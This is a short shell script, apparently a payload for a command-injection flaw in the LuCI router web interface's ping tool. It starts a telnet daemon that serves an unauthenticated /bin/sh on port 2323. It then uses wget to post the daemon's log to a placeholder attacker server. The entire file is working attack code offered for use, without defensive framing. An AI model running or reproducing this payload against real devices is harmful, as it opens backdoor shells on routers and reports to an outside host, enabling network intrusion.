#!/bin/sh
# Optional manual fallback payload for the stock LuCI ping injection.
# Replace __SERVER_IP__ with the local HTTP server address before use.
/usr/sbin/telnetd -l /bin/sh -p 2323 >/tmp/telnetd.log 2>&1 &
sleep 1
wget -q -O /dev/null --post-data="$(cat /tmp/telnetd.log 2>/dev/null)" \
    http://__SERVER_IP__:8000/telnet
